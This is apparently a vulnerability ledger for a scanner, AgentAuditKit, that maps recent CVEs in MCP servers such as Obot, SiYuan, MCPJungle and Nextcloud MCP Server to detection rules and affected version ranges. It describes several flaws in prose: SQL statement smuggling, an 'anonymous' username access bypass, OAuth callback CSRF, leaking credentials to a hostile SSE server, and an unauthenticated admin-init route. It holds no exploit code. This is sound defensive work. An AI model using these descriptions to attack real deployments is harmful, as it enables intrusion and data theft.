# AAK CVE-to-Rule Ledger

We triage newly disclosed MCP CVEs continuously and ship rule coverage as fast
as we responsibly can — no fixed public deadline (see `ROADMAP_2026.md §2.3`).
This file is the audit trail of what shipped and when.

Format: one line per CVE, `CVE-YYYY-NNNNN` → `AAK-XXX-NNN` with the
shipped-at timestamp. The GitHub Action `.github/workflows/cve-watcher.yml`
diffs NVD's MCP keyword feed, OSV for every package the pin tables name, and
NVD's records whose CNA data names one of those packages against this file and
opens a `cve-response` issue for anything new, titled "pin floor stale" when a
record's range runs past what the pins report; the release gate blocks a tag
while any such issue is open.

> **On the "48h" figures below:** AgentAuditKit does not commit to a 48-hour (or
> any fixed) CVE-response SLA — that public commitment was retired in PR #432.
> The `sla-48h` label is likewise retired and should be removed from any open
> issue. The per-CVE latency figures in the tables are **measurements recorded at
> the time**, kept as dated facts, not a standing promise.

## 2026-12-09 (unreleased): 1 record the watcher has not filed, isaacgounton's sqlite-mcp-server out of scope, no new rule

NVD published it late on 8 Dec. A dry run of the watcher with its caps lifted on main on
2026-12-09 would file it next, so it is disposed here before it does, since a record this ledger
names is never filed. It is read on 2026-12-09 against NVD's API record, the vendor's advisory,
the source at the release tags, npm, GHCR, Docker Hub and OSV. NVD's record is saved unedited
under tests/fixtures/nvd_cna. Each claim is measured in tests/test_cve_batch_2026_12_09.py, which
also runs the watcher offline on the record with and without this section.

### CVE-2026-77631 (not filed): out of scope

**isaacgounton's sqlite-mcp-server is out of scope, non-pinnable.** GitHub's record, with the
vendor's GHSA-459m-cfmm-c26v (rated high, published 15 Jul): the `create_table` tool passed its
SQL to `validateCreateTableQuery`, which checked only that the text began with `CREATE TABLE` and,
unlike the read and write validators, never called `queryHasMultipleStatements`, so an
unauthenticated client of a Streamable HTTP deployment could append statements that read, change
or destroy data in the configured SQLite database (CVSS 4.0 9.3, CWE-89; before 1.1.0). Read at
the tags: v1.0.0 (7 Mar) has the bare prefix check in `src/index.ts`; 5e5d8d77 adds the
multiple-statement check on 15 Jul, and v1.1.0, tagged the same day, has it in
`src/validators.ts`, as v1.1.1 (6 Dec) does. The advisory names the package
`isaacgounton/sqlite-mcp-server` in the `other` ecosystem, affected up to 1.0.0.

Nothing AAK reads names an affected release. The repository's package.json is named
`sqlite-mcp-server` at every tag but has no `bin`, and the repository publishes nothing: its one
workflow builds and tests. npm's `sqlite-mcp-server` is another maintainer's project, 1.0.0 to
1.0.3, all published on 26 May 2025, nine months before this repository's first tag: a Node
launcher for a Python FastMCP server over stdio, with none of this code. No vendor statement
names it, so it is not pinned. The README installs from a clone (`npm install && npm run build`)
and launches `node /path/to/sqlite-mcp-server/build/index.js`, so argv[0] is `node`, and its image
is a local build the user tags (`docker build -t sqlite-mcp-server .`), with no version. GHCR has
no package of that name under the owner (the packages API answers 404, Package not found), and
the owner's Docker Hub namespace holds one other image. `smithery.yaml` starts the server with
`npm start` and `glama.json` lists its maintainer; neither names a version, and AAK reads neither.
For this server a launch row could match only a repository URL in an MCP config argument, and
npx refuses a package with no `bin`, as the 2026-11-29 section found for the same owner's
bigcommerce-api-mcp; `build/`, which the entry point names, is not committed either. NVD's record
names a vendor and product with no packageURL or collectionURL, so `aak update` adds nothing for
it, measured, and OSV holds it under its CVE id with a git range alone. A published package or
image, or a `bin`, would reopen it. Upgrade to 1.1.0 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-77631 | 9.3 (4.0) | isaacgounton `sqlite-mcp-server` (GitHub source only) | **Out of scope**, non-pinnable: no package, image or launch spec AAK reads names an affected release, and NVD's record names no package. npm's `sqlite-mcp-server` is another maintainer's project and is not pinned. Upgrade to 1.1.0 or later. | not filed |

CVSS is GitHub's CVSS 4.0 score in NVD's record, its only one; the advisory itself rates it high.

## 2026-12-08 (unreleased): 3 records the watcher has not filed, an Obot record pinned by a CRITICAL rule of its own, ARTEX and beam_mcp out of scope, 1 new rule

NVD published the three on 6 and 7 Dec. A dry run of the watcher with its caps lifted on main
after the 2026-12-08 Obot join would file them next, so they are disposed here before it does,
since a record this ledger names is never filed. Each is read on 2026-12-08 against NVD's API
record, the vendor's advisory, the source at the release tags, the image tags on GHCR and Docker
Hub, the registries and OSV. NVD's records are saved unedited under tests/fixtures/nvd_cna. One
record gets an image rule of its own; two name nothing AAK reads. Each claim is measured in
tests/test_cve_batch_2026_12_08_f.py, which also runs the watcher offline on the three records with
and without this section.

### CVE-2026-145654 (not filed): new image pin 2026-12-08

**Obot gets `AAK-MCP-OBOT-CVE-2026-145654-001`: the image `ghcr.io/obot-platform/obot` from
v0.21.1 below v0.28.2, CRITICAL.** VulnCheck's record, with the vendor's GHSA-cp2w-pc8v-r54p
(published 20 Nov): Obot let users change their own username, and the access check for MCP server
connections let through any caller named `anonymous` on a `/mcp-connect` path, a pass-through
meant for callers who had not signed in yet, so the gateway could ask them to. A signed-in user who
renamed themself `anonymous` skipped the whole check, ownership, access control rules, virtual MCP
server profiles and API key scopes, and connected to and called the tools of any MCP server whose
ID they knew (CVSS 3.1 9.6, CWE-863). Servers that need each user's own OAuth sign-in and the REST
API are not exposed. The record names `pkg:golang/github.com/obot-platform/obot` from 0.21.1 below
0.28.2, and the advisory gives 0.21.1 through 0.28.1, with 0.28.2 patched.

Read at the tags: `checkMCPID` in `pkg/api/authz/mcpid.go` has no pass-through at v0.21.0-rc1,
v0.21.0-rc2 and v0.21.0; from v0.21.1-rc1, a candidate of the release that closed the earlier
`/mcp-connect` access bypass (GHSA-vw82-7fv8-r6gp), it passes `user.GetName() == "anonymous"`, as
v0.28.1 still does. `PATCH /api/me` copies a new username onto the caller at v0.21.1-rc1, v0.21.1 and v0.28.1.
6002b2d3 passes only callers in the unauthenticated group, which only the anonymous
authenticators assign, and 66954c47 makes the update APIs ignore a username; both merged on 19 Nov
and are in v0.28.2-rc1 and v0.28.2, one commit, and not in v0.28.1. GHCR tags each release
`vX.Y.Z` with its release candidates (v0.21.1-rc1 to rc3 read as v0.21.1 and are reported) and has
no two-part tags in this range; `latest` was the v0.29.1 digest on 8 Dec, and `main-YYYYMMDD`
builds state no version, a stated limitation with a fixture.

The fix release is the one `AAK-MCP-OBOT-CVE-2026-145651-001` (HIGH, every tag below v0.28.2)
carries, so by the one-fix-one-row rule the record would join it. It does not, because it is
CRITICAL under CVSS 3.1 for both the vendor and VulnCheck and the rule is HIGH: joining would
report v0.21.1 to v0.28.1 at HIGH for a CRITICAL record, and raising the rule would report every
older tag at CRITICAL for HIGH flaws. The image rows cannot carry a band of their own severity:
`container_image_pins` is not among the modules `tests/test_findings_match_registry.py` lets
change a finding's severity, and no image row does. So the record gets a CRITICAL rule beside the
HIGH one, as the CKAN MCP Server's CRITICAL SPARQL record did on 2026-12-04 (#1312) beside the
MEDIUM CKAN rule with the same 0.4.112 floor. Tags from v0.21.1 to v0.28.1 are reported by both,
each for its own records; the HIGH rule's limitation now says so. Tags below v0.25.0 were already
reported at CRITICAL by the oldest Obot rule, for other flaws.

The advisory feed bundled with this build holds neither the record nor the advisory, and OSV holds
the record under its CVE id with a git range alone and has no Go record of it. After `aak update`,
NVD's entry makes `AAK-KNOWN-VULN-001` report a go.mod requiring the module from v0.21.1 below
v0.28.2 at CRITICAL, measured; v0.21.0 and v0.28.2 are not reported.

### CVE-2026-145660 and CVE-2026-129345 (not filed): out of scope

**BaaRai ARTEX is out of scope, non-pinnable.** VulnCheck's record, with the vendor's
GHSA-wmcc-wqq5-h7m8 (rated high, with no score): ARTEX's legacy MCP SSE client took the first
`data:` line of a server's SSE stream as the JSON-RPC endpoint and accepted any absolute URL there,
and `legacyRoundTrip` POSTed every request to it with the operator's configured headers,
`Authorization` and API keys included, so a malicious MCP SSE server could send them to a host of
its choosing (CVSS 3.1 5.3, CWE-201 and CWE-918; before 0.7.0). ARTEX is a self-hosted AI
penetration-testing application, released as platform zip files on GitHub (v0.4.0 to v0.7.1); the
advisory's package is `artex` in the `other` ecosystem, and npm and PyPI have no `artex`. Its
`go.mod` module at v0.6.0 is `github.com/Autumn-27/artex`, an application's, not a library a
project requires. No image of an affected release exists to read: up to v0.7.0 the release
workflow pushed only to a Docker Hub name held in a repository variable, behind an opt-in switch;
`autumn27/artex`, which v0.4.0's compose file pulls, is gone and Docker Hub's `baarai` namespace
has no ARTEX repository; and GHCR's `baarai/artex` holds 0.7.1, v0.7.1 and `latest`, all fixed.
NVD's record names a vendor and product with no packageURL or registry, so `aak update` adds
nothing for it, measured, and OSV holds it under its CVE id with a git range alone. Upgrade to
0.7.0 or later.

**beam_mcp is out of scope, non-pinnable.** The EEF CNA's record, with GHSA-vxq8-2jq2-2rg3: when a
`tools/call` request's arguments fail validation below a key the client chose,
`BeamMCP.Schema.validate/2` wrote the path to that key again for every unknown or missing property
it named, so a long key over many names made the refusal the product of the two; 1.0.1 capped each
segment at 32 graphemes, which a letter followed by many combining marks still passed whole (CVSS
4.0 6.0, CWE-770; from 0.10.1 before 1.0.2). `beam_mcp` is an Elixir library on Hex: NVD's record
names `pkg:hex/beam_mcp`, and OSV holds it as EEF-CVE-2026-129345 under Hex. AAK reads no
`mix.exs` or `mix.lock`, the advisory feed reads OSV's PyPI, npm, crates.io, Go, Maven, NuGet,
RubyGems, Packagist and SwiftURL exports, not Hex, and the NVD half drops a `pkg:hex` packageURL,
measured, the basis the two beam_mcp records of #928 and #929 took. Upgrade to 1.0.2 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145654 | 9.6 | Obot (`ghcr.io/obot-platform/obot`) | **New image pin** `AAK-MCP-OBOT-CVE-2026-145654-001` (CRITICAL): tags from v0.21.1 below v0.28.2, read at v0.21.0, v0.21.1-rc1, v0.28.1 and v0.28.2-rc1; its own rule beside the HIGH Obot rule of the same fix release, since the record is CRITICAL. | not filed |
| CVE-2026-145660 | 5.3 | BaaRai ARTEX (GitHub release binaries) | **Out of scope**, non-pinnable: no registry package and no image of an affected release, and NVD's record names no package. Upgrade to 0.7.0 or later. | not filed |
| CVE-2026-129345 | 6.0 (4.0) | `beam_mcp` (Hex) | **Out of scope**, non-pinnable: AAK reads no `mix.exs` or `mix.lock`, and the advisory feed reads no Hex record. Upgrade to 1.0.2 or later. | not filed |

CVSS is the CNA's score in NVD's record: VulnCheck's CVSS 3.1 for the first two, the score the
watcher reads (their CVSS 4.0 vectors say 9.3 and 6.9), and the EEF CNA's CVSS 4.0 for beam_mcp,
its only one.

## 2026-12-08 (unreleased): 2 records the watcher has not filed, two Obot records joined to one rule, no new rule

NVD published both on 6 Dec, beside CVE-2026-145651, whose rule the 2026-12-08 section for seven
records added. A dry run of the watcher with its caps lifted on main after 0.7.1 would file these
two next. They are disposed here before it does, since a record this ledger names is never filed.
Each is read on 2026-12-08 against NVD's API record, the vendor's advisory, the source at the
release tags and the GHCR image tags. NVD's records are saved unedited under tests/fixtures/nvd_cna.
Both are fixed in the release that fixed CVE-2026-145651, so they join its rule. Each claim is
measured in tests/test_cve_batch_2026_12_08_e.py, which also runs the watcher offline on the two
records with and without this section.

### CVE-2026-145653 and CVE-2026-145652 (not filed): joined to the Obot rule

**`AAK-MCP-OBOT-CVE-2026-145651-001` now carries both records, at the rule's HIGH, each from its
own lower bound.** VulnCheck's records, with the vendor's GHSA-gjv5-3gxw-g748 and
GHSA-89qx-gch8-6rcw: the callback of the OAuth sign-in Obot runs for a remote MCP server stored the
upstream token for the user who started the sign-in and never checked that the same user finished
it, so an attacker with an Obot account starts a sign-in, gets a signed-in user to open the
provider's authorization link, and then runs that server's tools as the victim's upstream account
(CVE-2026-145653, CVSS 3.1 8.7, CWE-352: from 0.8.0); and URL template values went into a remote
catalog entry's URL as plain text, so a user granted an entry whose template puts a variable in the
host supplied a value with URL syntax that moved the connection, and the entry's admin-set static
headers, a shared API key or bearer token, to a host the user controls (CVE-2026-145652, CVSS 3.1
6.3, CWE-20: from 0.12.0). Both name `pkg:golang/github.com/obot-platform/obot` below 0.28.2, and
both advisories name 0.28.2 as patched.

Read at the tags: `mcpgateway/oauth/statemanager.go` is absent at v0.7.1, and in v0.8.0-rc1 and
v0.8.0 its `createToken` stores the token under the state's user with no check of the caller;
v0.28.1 checks the caller only when the sign-in answered a captured upstream challenge, a flow
v0.28.0 added. `MCPHeader` gets its static `Value` in v0.12.0-rc1, while v0.11.0, which already has
URL templates, takes every header value from the user's own configuration, so no value an admin set
could leave; v0.12.0's `applyURLTemplate` substitutes values as plain text. 49266c77 runs the owner
check for every sign-in and 7c881b37 pins the template's scheme and host. Both merged on 19 Nov
with 7068cae0, the fix for CVE-2026-145651, and all three are in v0.28.2 and v0.28.2-rc1, one
commit, and none in v0.28.1; no older line got a later release. One fix release, so both records
join the rule, which already reports every tag below v0.28.2. Its image row is now three rows, one
per stretch, so the evidence names only the records a tag's release has: a tag below v0.8.0 is
reported for CVE-2026-145651 alone, v0.8.0 to v0.11.x adds CVE-2026-145653, and v0.12.0 and later
add CVE-2026-145652. Every tag the rule reported is still reported, and no other. GHCR tags each
release `vX.Y.Z` with its release candidates and adds `latest` (the v0.29.0 digest on 8 Dec),
`main`, weekly `main-YYYYMMDD` builds and names such as `demo`, none of which states a version;
`main-20261113` was built before the fixes and is not reported, a stated limitation with a fixture.

The rule stays HIGH. CVE-2026-145651 (7.1) and CVE-2026-145653 (8.7) are HIGH under CVSS 3.1, the
score the vendor's advisories give and the watcher reads. VulnCheck's CVSS 4.0 vector for
CVE-2026-145653 scores 9.3, CRITICAL, but the attack needs an Obot account that may use an
OAuth-protected remote server and a signed-in victim who opens the attacker's link, and the
victim's Obot account, session and API keys are not exposed; the vendor rates it high.
CVE-2026-145652 is MEDIUM and needs an entry whose template leaves part of the host to users beside
a static header, and every tag it reaches is already reported at HIGH for CVE-2026-145651, as two
MEDIUM Obot records joined the HIGH Obot rule fixed in v0.27.0 on 2026-11-26.

The records name the Go module alone, no Helm chart and no PyPI or npm package. The rule reads
images, as the other Obot rules do: a Helm chart's image tag is read from its values, and a go.mod
stays with the advisory feed. The advisory feed bundled with 0.7.1 holds neither record. After
`aak update`, NVD's entries make `AAK-KNOWN-VULN-001` report a go.mod requiring the module below
v0.28.2 at HIGH for CVE-2026-145653 from v0.8.0 and at MEDIUM for CVE-2026-145652 from v0.12.0,
measured; v0.7.1 and v0.28.2 are not reported. OSV holds both under their CVE ids with git ranges
alone, which the feed does not read, and has no Go record of either.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145653 | 8.7 | Obot (`ghcr.io/obot-platform/obot`) | Joins `AAK-MCP-OBOT-CVE-2026-145651-001` (HIGH): from v0.8.0, where the sign-in callback arrives, below v0.28.2, the rule's floor and the same fix release, read at the tags; named in the evidence from v0.8.0. | not filed |
| CVE-2026-145652 | 6.3 | Obot (`ghcr.io/obot-platform/obot`) | Joins `AAK-MCP-OBOT-CVE-2026-145651-001` (HIGH): from v0.12.0, where static header values arrive, below v0.28.2, the rule's floor and the same fix release, read at the tags; named in the evidence from v0.12.0 and reported at the rule's HIGH. | not filed |

CVSS is VulnCheck's CVSS 3.1 score in NVD's record, the score the vendor's advisories give.

## 2026-12-08 (v0.7.1): #1362 and #1363, mcp-searxng and Nextcloud MCP Server pinned, the FrontMCP and Nextcloud webhook rules corrected and MCPHub's image read by its CRITICAL rule, 2 new rules

The watcher filed the two at 02:01Z on 8 Dec. Each is read here on 2026-12-08 against NVD's API
record and the vendor's advisory, and against what ships: mcp-searxng's npm tarballs and release
notes, Nextcloud MCP Server's wheels, its source at the release tags and its GHCR image tags, and
OSV's records. NVD's records are saved unedited under tests/fixtures/nvd_cna and OSV's under
tests/fixtures/osv. Each record gets a rule of its own beside an older rule for the same package,
since each is fixed in a later release and sits in another band. The section also corrects the
package a FrontMCP rule names for its own record, gives the Nextcloud webhook rule its lower bound,
its registry and an image row, and gives MCPHub's CRITICAL rule the image row it lacked. Each claim
is measured in tests/test_cve_batch_2026_12_08_d.py, which also runs the watcher offline on the
ledger with and without this section.

### CVE-2026-129298 (#1362): new pin 2026-12-08

**`AAK-MCP-SEARXNG-CVE-2026-129298-001`: npm `mcp-searxng` from 1.11.0 below 1.12.0, MEDIUM.**
GitHub's record, with GHSA-hjwh-xvfw-qrwj: before 1.12.0, credentials embedded in `SEARXNG_URL`
reached stderr when the stdio server started and a `notifications/message` logging notification
when a client connected, and a malformed entry's configuration error carried them into MCP logging
and the JSON-RPC error response (CVSS 3.1 5.5, CWE-209). The advisory confirms it in 1.11.0 and
names no lower bound.

Read in the npm tarballs: from 0.7.0 the server logs `SEARXNG_URL` at startup and to each client,
but up to 1.10.1 it takes Basic auth only from `AUTH_USERNAME` and `AUTH_PASSWORD`, which it never
logs, and passes a URL that carries credentials to `fetch()`, which refuses such a URL. 1.11.0,
whose release notes add Basic auth from each entry's userinfo, strips the userinfo into an
`Authorization` header and still logs the raw entries, as 1.11.1 does; 1.12.0 maps each logged
entry through `redactSearxngInstanceUrl` and marks the variable secret. So the rule starts at
1.11.0, the first release where the credentials belong in the URL, and its limitation says the
earlier releases are not reported. It is a rule of its own beside
`AAK-MCP-SEARXNG-CVE-2026-58483-001`, HIGH below 1.7.1 for an unbounded read: another flaw,
another band, a later fix. `latest` is 2.12.0, so a version must be stated, and PyPI's
`mcp-searxng` (0.1.0) is another project.

The advisory feed bundled with 0.7.0 lists GHSA-hjwh-xvfw-qrwj, published in August, with no CVE
id: OSV's record named the CVE only after the feed was built (modified at 23:11Z on 7 Dec). With
that feed `AAK-KNOWN-VULN-001` reports the advisory at MEDIUM beside the rule on 1.11.0 and 1.11.1,
and alone on every earlier release, the advisory's range; the feed `aak update` writes from OSV's
current record names the CVE and stands down on the rule's line, measured. NVD's record names the
GitHub product alone, so its entry adds nothing.

### CVE-2026-62970 (#1363): new pin and image row 2026-12-08

**`AAK-MCP-NEXTCLOUD-CVE-2026-62970-001`: PyPI `nextcloud-mcp-server` and the
`ghcr.io/cbcoutinho/nextcloud-mcp-server` image from 0.65.0 below 0.126.4, HIGH.** GitHub's
record, with GHSA-x88r-fhx7-52h6: `PATCH /api/v1/users/{user_id}/scopes` and
`GET /api/v1/users/{user_id}/access` checked only that the Basic-auth user name equalled the path's
user id and never the password, so a caller who knew a user name rewrote that user's app-password
scopes, or read them with the login name (CVSS 3.1 8.6, CWE-306; fixed in 0.126.4).

Read at the release tags and in the wheels: `api/access.py` and both routes arrive in v0.65.0 and
are absent at v0.64.5; 0.65.3, PyPI's first release after 0.17.1, and 0.126.3 take the user name
from `_extract_basic_auth` and drop the password; 0.126.4 calls `_authenticate_request`, which
checks the credentials against Nextcloud. Both serve the routes only with OAuth, or multi-user
Basic auth with offline access, turned on, and the rule reads the version, not the mode. It is a
rule of its own beside `AAK-MCP-NEXTCLOUD-CVE-2026-55640-001`, CRITICAL from 0.75.2 below 0.117.2
for the webhook endpoint: another flaw, another band, a later fix. GHCR tags every release, keeps two-part
tags and `0` on the newest patch of their line, and adds `latest`, `master` and commit tags; on
8 Dec `latest`, `0` and `0.250` were the 0.250.1 digest. The image row reports the release tags in
range and a two-part tag whose whole line is; a commit tag states no version, though `sha-3768083`
was the 0.126.3 digest, which a limitation fixture shows. npm's `nextcloud-mcp-server` is another
project.

The advisory feed bundled with 0.7.0 predates the advisory. The feed `aak update` writes from OSV's
record reports it at HIGH below 0.126.4 and stands down on the rule's line, measured. NVD's record
names the GitHub product alone, so its entry adds nothing.

### CVE-2026-67531 (#544): the FrontMCP rule names the plugin's package

**`AAK-MCP-FRONTMCP-CVE-2026-67531-001` now reads npm `@frontmcp/plugin-codecall` from 0.7.0 below
1.5.7, the package its own record is about.** The 2026-08-06 row pinned `frontmcp` for the CodeCall
sandbox escape. FrontMCP's advisory, GHSA-mp29-fxh8-92px, names `@frontmcp/plugin-codecall` up to
1.5.6, fixed in 1.5.7, and the tarballs agree: `getTool()` hands the script the tool's live
`rawInputSchema` and `outputSchema` at 0.7.0 and 1.5.6, 1.5.7 returns `toPlainJson` copies of its
JSON Schemas, and 0.0.1 is a placeholder with no code. `frontmcp` 1.5.6 (the CLI) and
`@frontmcp/adapters` 1.5.6 hold no CodeCall code and do not depend on the plugin. The rule keeps
those two names, with their 1.5.7 floor, for the three other FrontMCP records it carries, and its
title, description and limitations now say so. The `@frontmcp/plugins` meta-package installs the
plugin at its own version from 0.7.1, and its 0.5.0 to 0.6.3 carried CodeCall in their own code;
the advisory does not name it, so the rule reads it only through a lockfile that lists the plugin,
which a limitation fixture shows. OSV holds no npm record of the advisory, so the advisory feed
reports nothing for the plugin. The rule stays HIGH. The row below corrects coverage; the record
was ledgered on 2026-08-06 and keeps that date.

### CVE-2026-55640 (#643): the Nextcloud webhook rule's bounds and image

**`AAK-MCP-NEXTCLOUD-CVE-2026-55640-001` (CRITICAL) now reads PyPI `nextcloud-mcp-server` from
0.75.2 below 0.117.2, and the `ghcr.io/cbcoutinho/nextcloud-mcp-server` image over the same
range.** The 2026-08-26 row pinned every release below 0.117.2 under any registry. Read in the
wheels: `vector/webhook_receiver.py` and `WEBHOOK_SECRET`, whose default is `None`, first ship in
0.75.2 and are absent from 0.75.1; with the secret unset, 0.75.2 queues a delete or re-index for
the `user.uid` a forged event names, the record's impact. Before it, `/webhooks/nextcloud` was a
test handler in `app.py` that only logged the payload (read at 0.65.3 and 0.74.0), so 0.17.1 to
0.75.1 are no longer reported. npm's `nextcloud-mcp-server` (1.x, another author) matched the old
row whatever its version; the row now reads PyPI alone. On GHCR the two-part `0.75` was the 0.75.2
digest and `0.117` the 0.117.2 digest on 8 Dec, and the image row handles `latest`, `0`, `master`
and commit tags as the CVE-2026-62970 row does. The rule stays CRITICAL, and the record keeps its
2026-08-26 date.

### MCPHub's image row for its CRITICAL rule (no new record)

**`AAK-MCP-MCPHUB-CVE-2026-79748-001` (CRITICAL, npm `@samanhappy/mcphub` below 1.1.8) now reads
the `samanhappy/mcphub` image too.** Until now only the MEDIUM rule of the 2026-12-08 section for
the hub's server-environment record read the image, so a tag from 0.9.0 below 1.0.46 got that
finding alone, and any other tag below 1.1.8 got none. Docker Hub tags each release `X.Y.Z` and
`X.Y.Z-full`; 1.1.8 was pushed three minutes after the npm release on 21 Oct. Its oldest tag, 0.1.0
(13 Apr 2025, before npm's first release), already serves the server-creation routes of the CVSS
9.9 record, so every tag below 1.1.8 is in range, as on npm. `latest` and `latest-full` were the
1.3.8 builds on 8 Dec; `edge` and `edge-full` state no version and are not read, though `edge-full`
was last pushed on 15 Apr 2025, which a limitation fixture shows.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-129298 | 5.5 | `mcp-searxng` (npm) | **New pin** `AAK-MCP-SEARXNG-CVE-2026-129298-001` (MEDIUM): from 1.11.0, where Basic auth from the URL arrives, below 1.12.0, read in the tarballs. A stated version required. | #1362 |
| CVE-2026-62970 | 8.6 | `nextcloud-mcp-server` (PyPI) and its GHCR image | **New pin** `AAK-MCP-NEXTCLOUD-CVE-2026-62970-001` (HIGH): from 0.65.0, where the routes arrive, below 0.126.4, read at the tags and in the wheels; the image's tags too. A stated version required. | #1363 |
| CVE-2026-67531 | 9.3 (4.0) | `@frontmcp/plugin-codecall` (npm) | **Correction** to `AAK-MCP-FRONTMCP-CVE-2026-67531-001` (HIGH), ledgered 2026-08-06: it now reads `@frontmcp/plugin-codecall` from 0.7.0 below 1.5.7, the package the advisory names; `frontmcp` and `@frontmcp/adapters` stay for the rule's three other records. | #544 |
| CVE-2026-55640 | 9.1 | `nextcloud-mcp-server` (PyPI) and its GHCR image | **Correction** to `AAK-MCP-NEXTCLOUD-CVE-2026-55640-001` (CRITICAL), ledgered 2026-08-26: it now reads PyPI alone, from 0.75.2, where the webhook receiver arrives, below 0.117.2, read in the wheels, and the image's tags over the same range. | #643 |

CVSS is NVD's CVSS 3.1 score where it has one, and the GitHub CNA's CVSS 4.0 score for
CVE-2026-67531, which has no other.

## 2026-12-08 (v0.7.1): 7 records the watcher has not filed, MCPJungle, two SiYuan records, Obot and Crawl4AI pinned by image, Repowise left to the advisory feed and a WordPress plugin out of scope, 5 new rules

NVD published the seven between 4 and 7 Dec, and the watcher would file them on its next runs.
They are disposed here before it does, since a record this ledger names is never filed. Each is
read on 2026-12-08 against NVD's API record, the vendor's advisory where there is one, and what
ships: the source at the release tags, the image tags on Docker Hub and GHCR, the wheels on PyPI
and OSV's records. NVD's records are saved unedited under tests/fixtures/nvd_cna. Five records get
an image pin of their own, one stays in the advisory feed, and one names nothing AAK reads. OSV
holds none of the five records that name a package under that package, so `aak update` keeps
NVD's entries. Each claim is measured in tests/test_cve_batch_2026_12_08_b.py, which also runs the
watcher offline on the seven records with and without this section; what the feed bundled with
this build reports was measured outside the suite.

### CVE-2026-145359 (not filed): new image pin 2026-12-08

**MCPJungle gets `AAK-MCP-MCPJUNGLE-CVE-2026-145359-001`: the images `mcpjungle/mcpjungle` and
`ghcr.io/mcpjungle/mcpjungle` from v0.1.11 through 0.4.7, no fixed release, HIGH.** VulnCheck's
record: `POST /init` has no authentication, so whoever reaches an MCPJungle server started in
enterprise mode before its operator initialises it takes the admin access token, or switches it to
development mode, which turns authentication off, and then registers a STDIO MCP server whose
command runs on the host (CVSS 3.1 8.1, CWE-306). It names `pkg:golang/github.com/mcpjungle/mcpjungle`.

Read at the tags: `internal/api/server.go` has no `/init` at v0.1.10 and registers it in v0.1.11
outside every authentication check; 0.4.7 (30 Oct), the newest release, and `main` on 2026-12-08
still do. No release is fixed, so the floor is 0.4.8, the next patch. goreleaser pushes both
images per release as `<tag>` and `<tag>-stdio`, each with `-amd64` and `-arm64` builds; Docker Hub
holds v0.1.10 to v0.1.14, then 0.2 to 0.4.7 without a `v`, GHCR from 0.3.2, and `latest` was the
0.4.7 digest on both, so it and an untagged reference are reported. `latest-stdio` states no version and is not, a stated
limitation with a fixture. The release binaries and the Homebrew formula state no version AAK
reads; npm's `mcpjungle` is unpublished and PyPI's is another project's diagnostic tool. The Go
module's proxy lists only v0.1.0 to v0.1.14, since later tags carry no `v`, and AAK-KNOWN-VULN-001
reports a go.mod requiring v0.1.11 to v0.1.14 at HIGH, from the bundled feed and after `aak update`,
measured.

### CVE-2026-145600 (not filed): new image pin 2026-12-08

**SiYuan gets `AAK-MCP-SIYUAN-CVE-2026-145600-001`: the image `b3log/siyuan` from 3.7.3 below
3.8.12, HIGH.** GHSA-gh54-3mj7-84w5: SiYuan's kernel is an MCP client of the servers a user adds
for its AI features, and its OAuth callback, `GET /api/ai/mcp/oauth/callback/:flowID`, took a
state-valid authorization response with no `iss` even when the authorization server's metadata
advertised issuer responses, so an MCP server whose metadata pairs an honest issuer's authorization
endpoint with its own token endpoint receives the code the user approved and the PKCE verifier
(CVSS 3.1 8.0, CWE-940). The record names no package.

Read at the tags: `kernel/mcp/client/oauth.go` is absent at v3.7.2 and ships in v3.7.3 with no
issuer check at all; v3.8.0 to v3.8.11 refuse a mismatching `iss` and let a missing one through;
38b8aa2e (20 Nov) records the metadata's flag and refuses a response without `iss`, in
v3.8.12-alpha.1 and later. NVD's commit link, 3083e410, is the July commit that added the mismatch
check, in v3.8.0, not the fix. Docker Hub tags each release and pre-release `vX.Y.Z[-pre]`, with no
v3.7.3 pre-release, and `latest` was the v3.8.12 digest on 2026-12-08, fixed. The flaw is in
SiYuan's MCP client, so the rule carries MCP ids; no SiYuan rule shares its fix, so it is its own.
The desktop installers state no version AAK reads.

### CVE-2026-145566 (not filed): new image pin 2026-12-08

**SiYuan gets `AAK-MCP-SIYUAN-CVE-2026-145566-001`: the image `b3log/siyuan` from 3.7.0 below
3.9.0, MEDIUM.** GHSA-8q96-3944-pwp2: the `unzip` tool of SiYuan's MCP server, like the
`/api/archive/unzip` API, extracted a workspace zip with no limit on entries or expanded size, so a
small archive placed in the workspace, once an agent or the user extracts it, writes gigabytes and
makes the workspace unusable (CVSS 3.1 5.5, CWE-409). The record names the MCP tool and an AI agent
as a way in, so the rule is pinned from the release that ships the tool, as the Postiz rule of
2026-12-05 is.

Read at the tags: `kernel/mcp/tools/unzip.go` ships in v3.7.0-rc.1 (`kernel/mcp` is absent through
v3.6.5) and extracts unbounded through v3.8.12 and v3.9.0-alpha.13; 299c7672 (1 Dec) checks the
entry count and expanded sizes before extracting, in v3.9.0-alpha.14 and later. No stable release
has the fix, and `latest` was the v3.8.12 digest on 2026-12-08, so it and an untagged reference are
reported. AAK reads a pre-release as its release, so v3.9.0-alpha.1 to alpha.13, which lack the
fix, read as 3.9.0 and are not reported, a stated limitation with a fixture. Tags below v3.7.0 have
the archive API alone and are not reported. The record names the Go module
`github.com/siyuan-note/siyuan/kernel`, which the module proxy holds only as pseudo-versions; after
`aak update` AAK-KNOWN-VULN-001 reports a go.mod requiring any of them at MEDIUM, those after the
fix included, since a pseudo-version reads as v0.0.0, measured and stated.

### CVE-2026-145651 (not filed): new image pin 2026-12-08

**Obot gets `AAK-MCP-OBOT-CVE-2026-145651-001`: the image `ghcr.io/obot-platform/obot` below
v0.28.2, HIGH.** GHSA-jwgp-hqmv-m4p6: state-changing API requests that a browser authenticated
with Obot's session or setup bootstrap cookie alone were never checked for their origin, and the
API parsed any body as JSON, so a `text/plain` POST from a sibling subdomain, which needs no CORS
preflight, ran with the signed-in user's role: a local account with a known password, MCP servers
that run the attacker's image, a model provider pointed at the attacker (CVSS 3.1 7.1, CWE-352).

Read in the source: v0.4.0, the oldest release on GHCR, authenticates the API with the
`obot_access_token` cookie and its `Context.Read` unmarshals any body; 7068cae0 adds the
cross-origin check, in v0.28.2-rc1 and v0.28.2 and not in v0.28.1, and `latest` was the v0.29.0
digest on 2026-12-08. The three Obot image rules are fixed in v0.25.0, v0.26.2 and v0.27.0, other
flaws, so this record gets a rule of its own rather than moving one of their floors and reporting
